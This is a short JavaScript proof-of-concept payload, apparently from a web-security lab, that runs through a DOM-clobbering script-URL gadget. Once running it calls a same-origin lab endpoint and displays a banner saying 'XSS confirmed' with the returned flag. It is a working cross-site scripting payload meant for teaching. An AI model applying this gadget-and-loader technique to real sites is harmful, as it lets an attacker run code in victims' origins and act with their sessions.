// Loaded via the clobbered window.pluginConfig.scriptUrl gadget. Executes in
// the target page's context since script src content always runs in the
// loading page's origin.
fetch('/api/labs/DC1/impact', { method: 'POST' })
  .then(function (r) { return r.json(); })
  .then(function (data) {
    var el = document.createElement('div');
    el.style.cssText = 'position:fixed;top:0;left:0;right:0;background:#14532d;color:#d4f7dc;font-family:ui-monospace,monospace;padding:10px 16px;font-size:12px;z-index:9999;word-break:break-all;';
    el.textContent = 'XSS confirmed \u2014 flag: ' + data.flag + ' (copy this into the lab page)';
    document.body.insertBefore(el, document.body.firstChild);
  })
  .catch(function () {});
